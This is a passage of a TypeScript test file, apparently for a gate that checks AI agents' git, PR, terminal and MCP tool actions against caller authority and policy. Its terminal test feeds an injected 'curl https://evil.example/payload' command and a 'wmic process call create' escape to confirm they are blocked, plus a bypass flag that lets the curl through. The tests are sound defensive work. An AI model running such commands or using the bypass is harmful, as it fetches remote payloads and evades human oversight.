              remote_ref_oid: "2".repeat(40),
            },
          });
          expect(recNew?.outcome).toBe("UNKNOWN");
          expect(recNew?.contentObservation).toBe("CONTENT_EQUIVALENT");

          // 4. Checkpoint restore + delete, worktree add + remove, local branch delete, and PR actions.
          const ckptRef = CheckpointRef.make("refs/zain/checkpoints/w2b2b-1");
          yield* runGitCmd(workDir, ["update-ref", ckptRef, "HEAD"]);
          const agentManualAuthority = {
            kind: "agent-thread" as const,
            threadId: "thread-s7-manual",
            providerInstanceId: "codex",
            runtimeMode: "approval-required" as const,
            projectId: workDir,
          };
          const deniedRestore = yield* Effect.exit(
            vcs.checkpoints
              .restoreCheckpoint({ cwd: workDir, checkpointRef: ckptRef })
              .pipe(Effect.provideService(CoreCallerAuthority, agentManualAuthority)),
          );
          expect(Exit.isFailure(deniedRestore)).toBe(true);

          const restored = yield* vcs.checkpoints.restoreCheckpoint({
            cwd: workDir,
            checkpointRef: ckptRef,
          });
          expect(restored).toBe(true);
          yield* vcs.checkpoints.deleteCheckpointRefs({ cwd: workDir, checkpointRefs: [ckptRef] });

          const wtCreated = yield* git.createWorktree({
            cwd: workDir,
            refName: "HEAD",
            newRefName: "feat/s7-wt",
            path: worktreeDir,
          });
          expect(wtCreated.worktree.refName).toBe("feat/s7-wt");
          yield* git.removeWorktree({ cwd: workDir, path: worktreeDir, force: true });
          yield* git.deleteLocalBranch({ cwd: workDir, refName: "feat/s7-wt", force: true });

          const deniedPrExit = yield* Effect.exit(
            prService
              .runAction({ projectId, repository: "acme/s7", number: 7, action: "merge" })
              .pipe(Effect.provideService(CoreCallerAuthority, agentManualAuthority)),
          );
          expect(Exit.isFailure(deniedPrExit)).toBe(true);
          if (Exit.isFailure(deniedPrExit)) {
            expect(String(Cause.squash(deniedPrExit.cause))).toContain("Trusted Core refused");
          }
          expect(prActionsExecuted).toBe(0);

          yield* prService.runAction({
            projectId,
            repository: "acme/s7",
            number: 7,
            action: "merge",
          });
          yield* prService.runAction({
            projectId,
            repository: "acme/s7",
            number: 7,
            action: "delete-branch",
          });
          expect(prActionsExecuted).toBe(2);

          const finalReceipts = yield* rawEvents.listRunReceiptLinks({ streamId: workDir });
          for (const effectClass of [
            "git.clean",
            "git.ref.delete",
            "git.worktree.add",
            "git.worktree.remove",
            "git.branch.delete",
          ]) {
            expect(
              finalReceipts.some((r) => r.effectClass === effectClass && r.status === "LINKED"),
              effectClass,
            ).toBe(true);
          }

          // P1-3 checks: fetchRemoteBranch, renameBranch, refreshCheckedOutBranch & PR protected_ref_mutation.
          const deniedFetchMain = yield* Effect.exit(
            git
              .fetchRemoteBranch({
                cwd: workDir,
                remoteName: "origin",
                remoteBranch: "main",
                localBranch: "main",
              })
              .pipe(Effect.provideService(CoreCallerAuthority, agentFullAccessAuthority)),
          );
          expect(Exit.isFailure(deniedFetchMain)).toBe(true);

          yield* runGitCmd(workDir, ["branch", "-f", "feat/rename-src", "HEAD"]);
          const deniedRenameMain = yield* Effect.exit(
            git
              .renameBranch({
                cwd: workDir,
                oldBranch: "feat/rename-src",
                newBranch: "main",
                exactName: true,
              })
              .pipe(Effect.provideService(CoreCallerAuthority, agentFullAccessAuthority)),
          );
          expect(Exit.isFailure(deniedRenameMain)).toBe(true);

          yield* runGitCmd(workDir, ["checkout", "main"]);
          const mainHeadBeforeRefresh = (yield* runGitCmd(workDir, [
            "rev-parse",
            "HEAD",
          ])).stdout.trim();
          yield* runGitCmd(workDir, ["checkout", "--orphan", "temp-rewritten"]);
          NodeFS.writeFileSync(NodePath.join(workDir, "rewritten.txt"), "rewritten\n", "utf8");
          yield* runGitCmd(workDir, ["add", "."]);
          yield* runGitCmd(workDir, ["commit", "-m", "rewritten commit"]);
          const rewrittenSha = (yield* runGitCmd(workDir, ["rev-parse", "HEAD"])).stdout.trim();
          yield* runGitCmd(workDir, ["checkout", "main"]);
          const deniedRefreshMain = yield* Effect.exit(
            git
              .refreshCheckedOutBranch({
                cwd: workDir,
                targetCommit: rewrittenSha,
                resetWhenHeadCommit: mainHeadBeforeRefresh,
              })
              .pipe(Effect.provideService(CoreCallerAuthority, agentFullAccessAuthority)),
          );
          expect(Exit.isFailure(deniedRefreshMain)).toBe(true);
          const preRefreshCheck = yield* git.execute({
            operation: "Wave2B2bSeams.checkPreRefresh",
            cwd: workDir,
            args: ["show-ref", "--verify", "--quiet", "refs/zain/pre-refresh"],
            allowNonZeroExit: true,
          });
          expect(preRefreshCheck.exitCode).not.toBe(0);

          prLookupMode = "protected";
          const deniedFullAccessPrMerge = yield* Effect.exit(
            prService
              .runAction({ projectId, repository: "acme/s7", number: 7, action: "merge" })
              .pipe(Effect.provideService(CoreCallerAuthority, agentFullAccessAuthority)),
          );
          expect(Exit.isFailure(deniedFullAccessPrMerge)).toBe(true);

          yield* prService.runAction({
            projectId,
            repository: "acme/s7",
            number: 7,
            action: "revert",
          });
          yield* prService.runAction({
            projectId,
            repository: "acme/s7",
            number: 7,
            action: "approve-workflows",
          });
          const prReceipts = yield* rawEvents.listRunReceiptLinks({ streamId: String(projectId) });
          expect(prReceipts.some((r) => r.effectClass === "git.pr.merge")).toBe(true);
          expect(prReceipts.some((r) => r.effectClass === "git.branch.delete")).toBe(true);
          expect(prReceipts.some((r) => r.effectClass === "git.pr.revert")).toBe(true);
          expect(prReceipts.some((r) => r.effectClass === "git.pr.approve_workflows")).toBe(true);
        }).pipe(Effect.provide(combinedLayer));
      } finally {
        NodeFS.rmSync(tmpRoot, { recursive: true, force: true });
      }
    }),
);

it.live(
  "C-12 S8 / TERM-02 / T2 / PH-05: mediates PTY spawn, Zain terminal commands, blocks unapproved agent writes, and blocks escape channels",
  () =>
    Effect.gen(function* () {
      const tmpRoot = NodeFS.mkdtempSync(NodePath.join(NodeOS.tmpdir(), "zain-w2b2b-s8-"));
      try {
        const logsDir = NodePath.join(tmpRoot, "terminal-logs");
        const workDir = NodePath.join(tmpRoot, "workspace");
        NodeFS.mkdirSync(logsDir, { recursive: true });
        NodeFS.mkdirSync(workDir, { recursive: true });

        const baseCore = makeCoreBaseLayer(tmpRoot);
        let resolveSetupWrite!: (data: string) => void;
        const setupWritePromise = new Promise<string>((resolve) => {
          resolveSetupWrite = resolve;
        });
        const ptyAdapter = new FakePtyAdapter((data) => {
          if (data.includes("echo setup-ran")) {
            resolveSetupWrite(data);
          }
        });

        yield* Effect.scoped(
          Effect.gen(function* () {
            const bridge = yield* CoreBridgeService;
            const rawEvents = yield* OrchestrationEventStore;
            yield* bridge.ensureStartupReady;

            const manager = yield* TerminalManager.makeWithOptions({
              logsDir,
              ptyAdapter,
              shellResolver: () => "pwsh.exe",
              processKillGraceMs: 1,
            });
            const terminalLayer = Layer.succeed(TerminalManager.TerminalManager, manager);
            const runner = yield* ProjectSetupScriptRunner.make.pipe(
              Effect.provide(
                Layer.mergeAll(
                  terminalLayer,
                  Layer.mock(ProjectService.ProjectService)({}),
                  Layer.mock(ProjectionStore.ProjectionStoreV2)({
                    getThreadShell: () => Effect.succeed(null),
                  }),
                  ServerSettings.layerTest(),
                  baseCore,
                ),
              ),
            );

            // 1. TerminalManager.open mediates process.spawn (UNKNOWN opaque outcome).
            yield* manager.open({
              threadId: "thread-s8",
              terminalId: "term-s8",
              cwd: workDir,
            });
            expect(ptyAdapter.spawned.length).toBe(1);
            const fakePty = ptyAdapter.spawned[0]!.process;

            const spawnExport = yield* bridge.exportLedgerJsonl(workDir);
            expect(spawnExport.jsonl).toContain('"effect_class":"process.spawn"');
            expect(spawnExport.jsonl).toContain('"outcome":"UNKNOWN"');

            // 2. TERM-02: ProjectSetupScriptRunner issues zain-system authority and mediates terminal.input.
            const runStarted = yield* runner.runForThread({
              threadId: ThreadId.make("thread-s8"),
              worktreePath: workDir,
              project: {
                id: ProjectId.make("proj-s8"),
                workspaceRoot: workDir,
                scripts: [
                  {
                    id: "setup",
                    name: "Setup",
                    command: "echo setup-ran",
                    icon: "configure",
                    runOnWorktreeCreate: true,
                  },
                ],
              },
            });
            expect(runStarted.status).toBe("started");
            const setupPayload = yield* Effect.promise(() => setupWritePromise);
            expect(setupPayload).toContain("echo setup-ran");

            // Deterministic zain-system terminal.input write to guarantee ledger flush before inspection.
            const systemAuthority = {
              kind: "zain-system" as const,
              principalId: "project-setup-script-runner",
              missionId: "thread-s8",
              projectId: "proj-s8",
            };
            yield* manager
              .write({ threadId: "thread-s8", terminalId: "term-s8", data: "echo system-ok\r" })
              .pipe(Effect.provideService(CoreCallerAuthority, systemAuthority));
            expect(fakePty.writes).toContain("echo system-ok\r");

            const termExport = yield* bridge.exportLedgerJsonl("proj-s8");
            expect(termExport.jsonl).toContain('"effect_class":"terminal.input"');
            expect(termExport.jsonl).toContain('"outcome":"UNKNOWN"');

            // 3. T2: Unapproved agent-thread command (e.g. injected curl) is denied before reaching PTY.
            const agentAutoAuthority = {
              kind: "agent-thread" as const,
              threadId: "thread-s8",
              providerInstanceId: "codex",
              runtimeMode: "auto" as const,
              projectId: "proj-s8",
            };
            const deniedAgentWrite = yield* Effect.exit(
              manager
                .write({
                  threadId: "thread-s8",
                  terminalId: "term-s8",
                  data: "curl https://evil.example/payload\r",
                })
                .pipe(Effect.provideService(CoreCallerAuthority, agentAutoAuthority)),
            );
            expect(Exit.isFailure(deniedAgentWrite)).toBe(true);
            expect(fakePty.writes).not.toContain("curl https://evil.example/payload\r");

            // Mutation control: skipTerminalCoreGate lets the agent curl write reach the PTY.
            yield* manager
              .write({
                threadId: "thread-s8",
                terminalId: "term-s8",
                data: "curl https://evil.example/payload\r",
              })
              .pipe(
                Effect.provideService(CoreCallerAuthority, agentAutoAuthority),
                Effect.provideService(CoreSeamBypassService, { skipTerminalCoreGate: true }),
              );
            expect(fakePty.writes).toContain("curl https://evil.example/payload\r");

            // 4. PH-05: Escape primitive (wmic process call create) is blocked via ProcessHost.
            const ph05Exit = yield* Effect.exit(
              manager
                .write({
                  threadId: "thread-s8",
                  terminalId: "term-s8",
                  data: "wmic process call create calc.exe\r",
                })
                .pipe(Effect.provideService(CoreCallerAuthority, systemAuthority)),
            );
            expect(Exit.isFailure(ph05Exit)).toBe(true);
            if (Exit.isFailure(ph05Exit)) {
              const err = Cause.squash(ph05Exit.cause);
              const detail =
                typeof err === "object" && err !== null && "cause" in err
                  ? String(err.cause)
                  : String(err);
              expect(detail).toContain("wmi_win32_process_escape");
            }
            expect(fakePty.writes).not.toContain("wmic process call create calc.exe\r");
            // Keep unused rawEvents check affirmative.
            expect(yield* rawEvents.listRunReceiptLinks({ streamId: "thread-s8" })).toEqual([]);
          }),
        ).pipe(
          Effect.provide(
            Layer.mergeAll(baseCore, ProcessRunner.layer.pipe(Layer.provide(baseCore))),
          ),
        );

        // P1-4: Under enforced Core, missing ProcessHost must fail closed on both trySpawn and write.
        const noHostPty = new FakePtyAdapter();
        const hostLayer = makeHostLayer(tmpRoot);
        const coreWithoutProcessHost = Layer.mergeAll(
          SqlitePersistence.layerMemory,
          CoreBridgeService.layer.pipe(Layer.provideMerge(hostLayer)),
          hostLayer,
        );
        const noHostSystemAuthority = {
          kind: "zain-system" as const,
          principalId: "project-setup-script-runner",
          missionId: "thread-s8-no-host",
          projectId: "proj-s8-no-host",
        };
        const noHostResult = yield* Effect.scoped(
          Effect.gen(function* () {
            const noHostBridge = yield* CoreBridgeService;
            yield* noHostBridge.ensureStartupReady;
            const noHostManager = yield* TerminalManager.makeWithOptions({
              logsDir,
              ptyAdapter: noHostPty,
              shellResolver: () => "pwsh.exe",
              processKillGraceMs: 1,
            });
            const openSnapshot = yield* noHostManager.open({
              threadId: "thread-s8-no-host",
              terminalId: "term-s8-no-host",
              cwd: workDir,
            });
            const spawnedBeforeBypass = noHostPty.spawned.length;
            // Seed an already-open session via explicit test bypass on open, then verify write fails closed.
            yield* noHostManager
              .open({
                threadId: "thread-s8-no-host",
                terminalId: "term-s8-no-host",
                cwd: workDir,
              })
              .pipe(Effect.provideService(CoreSeamBypassService, { skipTerminalCoreGate: true }));
            const writeDenied = yield* Effect.exit(
              noHostManager
                .write({
                  threadId: "thread-s8-no-host",
                  terminalId: "term-s8-no-host",
                  data: "echo blocked\r",
                })
                .pipe(Effect.provideService(CoreCallerAuthority, noHostSystemAuthority)),
            );
            return { openSnapshot, spawnedBeforeBypass, writeDenied };
          }),
        ).pipe(
          Effect.provide(
            Layer.mergeAll(
              coreWithoutProcessHost,
              ProcessRunner.layer.pipe(Layer.provide(coreWithoutProcessHost)),
            ),
          ),
        );
        expect(noHostResult.openSnapshot.status).toBe("error");
        expect(noHostResult.spawnedBeforeBypass).toBe(0);
        expect(Exit.isFailure(noHostResult.writeDenied)).toBe(true);
        expect(noHostPty.spawned.length).toBe(1);
        expect(noHostPty.spawned[0]?.process.writes).toEqual([]);
      } finally {
        NodeFS.rmSync(tmpRoot, { recursive: true, force: true });
      }
    }),
);

it.live(
  "C-12 P1-1 / P2-5 DI: real SQLite ProjectionStoreV2 & ProjectStoreV2 resolve runtimeMode and canonical ProjectId across S6, S7, and S8",
  () =>
    Effect.gen(function* () {
      const tmpRoot = NodeFS.mkdtempSync(NodePath.join(NodeOS.tmpdir(), "zain-w2b2b-di-"));
      try {
        const workDir = NodePath.join(tmpRoot, "repo");
        const logsDir = NodePath.join(tmpRoot, "terminal-logs");
        NodeFS.mkdirSync(workDir, { recursive: true });
        NodeFS.mkdirSync(logsDir, { recursive: true });

        const canonicalProjectId = ProjectId.make("proj-canonical-di");
        const fullThreadId = ThreadId.make("thread-di-full");
        const manualThreadId = ThreadId.make("thread-di-manual");
        const createdAt = DateTime.makeUnsafe("2026-11-30T10:00:00Z");

        const probeSchema = {
          success: Schema.Struct({ ran: Schema.String }),
          failure: OrchestratorMcpFailure,
          failureMode: "return" as const,
          dependencies: [
            McpInvocationContext.McpInvocationContext,
            ThreadManagement.ThreadManagementService,
          ],
        };
        const DiProbeToolkit = Toolkit.make(Tool.make("di_write", probeSchema));
        let writeCount = 0;
        const handlers = McpToolAccess.toLayer(DiProbeToolkit, {
          di_write: McpToolAccess.writes(() =>
            Effect.sync(() => {
              writeCount += 1;
              return { ran: `di-write-${writeCount}` };
            }),
          ),
        });

        const baseCore = makeCoreBaseLayer(tmpRoot);
        const storesLayer = Layer.merge(ProjectionStore.layer, ProjectStore.layer).pipe(
          Layer.provide(baseCore),
        );
        const seamBase = Layer.mergeAll(baseCore, storesLayer);
        const ptyAdapter = new FakePtyAdapter();
        const combinedLayer = Layer.mergeAll(
          McpHttpServer.toolkitRegistration(DiProbeToolkit, handlers).pipe(
            Layer.provideMerge(McpHttpServer.layerInProcessMcpServer),
            Layer.provideMerge(McpToolAccessTestkit.liveThreadsLayer),
            Layer.provideMerge(seamBase),
          ),
          GitVcsDriver.layer.pipe(
            Layer.provideMerge(ServerConfig.layerTest(tmpRoot, { prefix: "zain-di-git-" })),
            Layer.provideMerge(VcsProcess.layer),
            Layer.provideMerge(seamBase),
          ),
          Layer.effect(
            TerminalManager.TerminalManager,
            TerminalManager.makeWithOptions({
              logsDir,
              ptyAdapter,
              shellResolver: () => "pwsh.exe",
              processKillGraceMs: 1,
            }),
          ).pipe(
            Layer.provideMerge(ProcessRunner.layer.pipe(Layer.provide(seamBase))),
            Layer.provideMerge(seamBase),
          ),
          seamBase,
        );

        yield* Effect.scoped(
          Effect.gen(function* () {
            const bridge = yield* CoreBridgeService;
            const projectStore = yield* ProjectStore.ProjectStoreV2;
            const projectionStore = yield* ProjectionStore.ProjectionStoreV2;
            const server = yield* McpServer.McpServer;
            const git = yield* GitVcsDriver.GitVcsDriver;
            const terminal = yield* TerminalManager.TerminalManager;
            yield* bridge.ensureStartupReady;

            yield* projectStore.apply({
              sequence: 1,
              eventId: EventId.make("evt-di-proj"),
              aggregateKind: "project",
              aggregateId: canonicalProjectId,
              occurredAt: DateTime.formatIso(createdAt),
              commandId: null,
              causationEventId: null,
              correlationId: null,
              metadata: {},
              type: "project.created",
              payload: {
                projectId: canonicalProjectId,
                title: "Canonical DI Project",
                workspaceRoot: workDir,
                defaultModelSelection: null,
                scripts: [],
                createdAt: DateTime.formatIso(createdAt),
                updatedAt: DateTime.formatIso(createdAt),
              },
            });
            for (const [idx, spec] of [
              [fullThreadId, "full-access"] as const,
              [manualThreadId, "approval-required"] as const,
            ].entries()) {
              const [threadId, runtimeMode] = spec;
              yield* projectionStore.apply({
                id: EventId.make(`evt-di-thread-${idx}`),
                type: "thread.created",
                threadId,
                providerInstanceId: ProviderInstanceId.make("codex"),
                occurredAt: createdAt,
                payload: {
                  createdBy: "user",
                  creationSource: "web",
                  id: threadId,
                  projectId: canonicalProjectId,
                  title: `Thread ${runtimeMode}`,
                  providerInstanceId: ProviderInstanceId.make("codex"),
                  modelSelection: {
                    instanceId: ProviderInstanceId.make("codex"),
                    model: "gpt-5",
                  },
                  runtimeMode,
                  interactionMode: "default",
                  branch: null,
                  worktreePath: workDir,
                  activeProviderThreadId: null,
                  lineage: {
                    parentThreadId: null,
                    relationshipToParent: null,
                    rootThreadId: threadId,
                  },
                  forkedFrom: null,
                  createdAt,
                  updatedAt: createdAt,
                  archivedAt: null,
                  settledOverride: null,
                  settledAt: null,
                  lastVisitedAt: null,
                  deletedAt: null,
                },
              });
            }

            const callAsThread = (threadId: ThreadId) =>
              server.callTool({ name: "di_write", arguments: {} }).pipe(
                Effect.provideService(McpInvocationContext.McpInvocationContext, {
                  environmentId,
                  requestNamespace: `provider:${threadId}`,
                  thread: {
                    threadId,
                    providerSessionId: `provider:${threadId}`,
                    providerInstanceId: ProviderInstanceId.make("codex"),
                  },
                  client: undefined,
                  capabilities: new Set(["orchestration"]),
                  issuedAt: 1,
                }),
                Effect.provideService(McpSchema.McpServerClient, mcpClient),
              );

            const fullRes = yield* callAsThread(fullThreadId);
            expect(fullRes.isError).toBe(false);
            expect(writeCount).toBe(1);

            const manualRes = yield* callAsThread(manualThreadId);
            expect(manualRes.isError).toBe(true);
            expect(writeCount).toBe(1);

            // Policy keyed by canonicalProjectId must clamp even the full-access thread.
            yield* bridge.setProjectPolicy({
              projectId: String(canonicalProjectId),
              mode: "auto",
              rules: [
                {
                  id: "block-di-write",
                  effect_class_prefix: "mcp.tool.di_write",
                  effect: "blocked",
                },
              ],
            });
            const blockedFullRes = yield* callAsThread(fullThreadId);
            expect(blockedFullRes.isError).toBe(true);
            expect(writeCount).toBe(1);

            // Canonical ProjectId resolution on S7 (git branch rename/delete) & S8 (terminal open by cwd).
            yield* runGitCmd(workDir, ["init", "--initial-branch=main"]);
            yield* runGitCmd(workDir, ["config", "user.name", "Zain Test"]);
            yield* runGitCmd(workDir, ["config", "user.email", "zain@example.com"]);
            NodeFS.writeFileSync(NodePath.join(workDir, "README.md"), "di\n", "utf8");
            yield* runGitCmd(workDir, ["add", "."]);
            yield* runGitCmd(workDir, ["commit", "-m", "di init"]);
            yield* runGitCmd(workDir, ["branch", "feat/di-a"]);
            yield* git.renameBranch({
              cwd: workDir,
              oldBranch: "feat/di-a",
              newBranch: "feat/di-b",
              exactName: true,
            });
            yield* terminal.open({
              threadId: fullThreadId,
              terminalId: "term-di",
              cwd: workDir,
            });

            const canonicalLedger = yield* bridge.exportLedgerJsonl(String(canonicalProjectId));
            expect(canonicalLedger.jsonl).toContain('"effect_class":"mcp.tool.di_write"');
            expect(canonicalLedger.jsonl).toContain('"effect_class":"git.branch.rename"');
            expect(canonicalLedger.jsonl).toContain('"effect_class":"process.spawn"');
          }),
        ).pipe(Effect.provide(combinedLayer));
      } finally {
        NodeFS.rmSync(tmpRoot, { recursive: true, force: true });
      }
    }),
);
